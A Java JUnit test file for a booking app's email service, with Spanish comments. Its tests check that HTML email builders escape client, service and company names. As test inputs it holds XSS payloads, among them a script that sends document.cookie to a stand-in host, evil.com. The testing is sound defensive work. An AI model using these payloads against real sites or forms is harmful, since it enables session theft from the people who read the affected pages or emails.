package com.vinda.vinda.service.impl;

import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Nested;
import org.junit.jupiter.api.Test;

import static org.assertj.core.api.Assertions.assertThat;

/**
 * FIX-A (2026-05-22 Agent C): tests pure-function para los builders HTML de los emails
 * del flujo Laura V1.0 (sendManualBookingExpired + sendManualBookingPendingNotification).
 * <p>
 * Estrategia: testeo de funciones package-private estáticas (sin Spring context) —
 * mismo patrón que EmailNotificationLF3Test. Verifica que escapeHtml() neutraliza
 * payloads XSS en clientName / serviceName / companyName antes de interpolar en HTML.
 * <p>
 * Vector de ataque mitigado: owner malicioso pone nombre de empresa con &lt;script&gt;
 * embebido, o cliente malicioso pone nombre con onerror= en el booking form público.
 * Sin escape, el email rendea HTML controlado por usuario.
 */
@DisplayName("FIX-A — Email manual booking V1.0 Laura: XSS escaping")
class EmailNotificationManualBookingTest {

    // ═══════════════════════════════════════════════════════════════════════════
    //  buildManualBookingExpiredHtml — CLIENT-facing (serviceName + companyName)
    // ═══════════════════════════════════════════════════════════════════════════

    @Nested
    @DisplayName("buildManualBookingExpiredHtml — escape de serviceName + companyName")
    class ManualBookingExpiredTests {

        @Test
        @DisplayName("companyName con <script> payload → escape produce &lt;script&gt;")
        void companyNameXssScriptEscaped() {
            String html = EmailNotificationServiceImpl.buildManualBookingExpiredHtml(
                    "Sesion psicologia",
                    "<script>alert(1)</script>"
            );

            // El payload literal NO debe aparecer (tag interpretable por el cliente de email)
            assertThat(html).doesNotContain("<script>alert(1)</script>");
            // Debe aparecer escapado: &lt;script&gt;alert(1)&lt;/script&gt;
            assertThat(html).contains("&lt;script&gt;alert(1)&lt;/script&gt;");
        }

        @Test
        @DisplayName("serviceName con <img onerror> payload → escape lo neutraliza")
        void serviceNameXssImgOnerrorEscaped() {
            String html = EmailNotificationServiceImpl.buildManualBookingExpiredHtml(
                    "<img src=x onerror=alert(1)>",
                    "Clinica Laura"
            );

            // Tag literal no debe aparecer en el HTML del body
            assertThat(html).doesNotContain("<img src=x onerror=alert(1)>");
            assertThat(html).contains("&lt;img src=x onerror=alert(1)&gt;");
        }

        @Test
        @DisplayName("texto normal sin payload → escape NO rompe el body legible")
        void normalTextStillReadable() {
            String html = EmailNotificationServiceImpl.buildManualBookingExpiredHtml(
                    "Sesion psicologia 50 min",
                    "Clinica Laura Gonzalez"
            );

            assertThat(html).contains("Sesion psicologia 50 min");
            assertThat(html).contains("Clinica Laura Gonzalez");
            assertThat(html).contains("fue cancelada automaticamente");
        }

        @Test
        @DisplayName("payload con ampersand y comillas → escapa & como &amp; y \" como &quot;")
        void ampersandAndQuoteEscaped() {
            String html = EmailNotificationServiceImpl.buildManualBookingExpiredHtml(
                    "Tom & Jerry's service",
                    "Salon \"Premium\""
            );

            // & sin escapar sería interpretado por el parser HTML — debe ser &amp;
            assertThat(html).contains("Tom &amp; Jerry");
            assertThat(html).contains("&quot;Premium&quot;");
            // Literal "& " sin escape no debe aparecer (porque el escape lo transforma)
            assertThat(html).doesNotContain("Tom & Jerry");
        }
    }

    // ═══════════════════════════════════════════════════════════════════════════
    //  buildManualBookingPendingHtml — OWNER-facing (clientName + serviceName)
    // ═══════════════════════════════════════════════════════════════════════════

    @Nested
    @DisplayName("buildManualBookingPendingHtml — escape de clientName + serviceName")
    class ManualBookingPendingTests {

        @Test
        @DisplayName("clientName con <script> en booking form publico → escape lo neutraliza")
        void clientNameXssScriptEscaped() {
            // Vector de ataque real: el booking form publico permite ingresar clientName
            // como string libre. Sin validación HTML estricta, un cliente malicioso puede
            // inyectar payload que renderea cuando el owner abre el email.
            String html = EmailNotificationServiceImpl.buildManualBookingPendingHtml(
                    "<script>fetch('//evil.com?'+document.cookie)</script>",
                    "Psicologia"
            );

            assertThat(html).doesNotContain("<script>fetch");
            assertThat(html).contains("&lt;script&gt;fetch");
        }

        @Test
        @DisplayName("serviceName con HTML payload → escape neutraliza")
        void serviceNameXssEscaped() {
            String html = EmailNotificationServiceImpl.buildManualBookingPendingHtml(
                    "Juan Perez",
                    "<a href=javascript:alert(1)>click</a>"
            );

            assertThat(html).doesNotContain("<a href=javascript:alert(1)>");
            assertThat(html).contains("&lt;a href=javascript:alert(1)&gt;");
        }

        @Test
        @DisplayName("texto normal sin payload → body legible para el owner")
        void normalTextReadableForOwner() {
            String html = EmailNotificationServiceImpl.buildManualBookingPendingHtml(
                    "Maria Gonzalez",
                    "Sesion individual"
            );

            assertThat(html).contains("Maria Gonzalez");
            assertThat(html).contains("Sesion individual");
            assertThat(html).contains("esperando tu confirmacion");
        }
    }
}
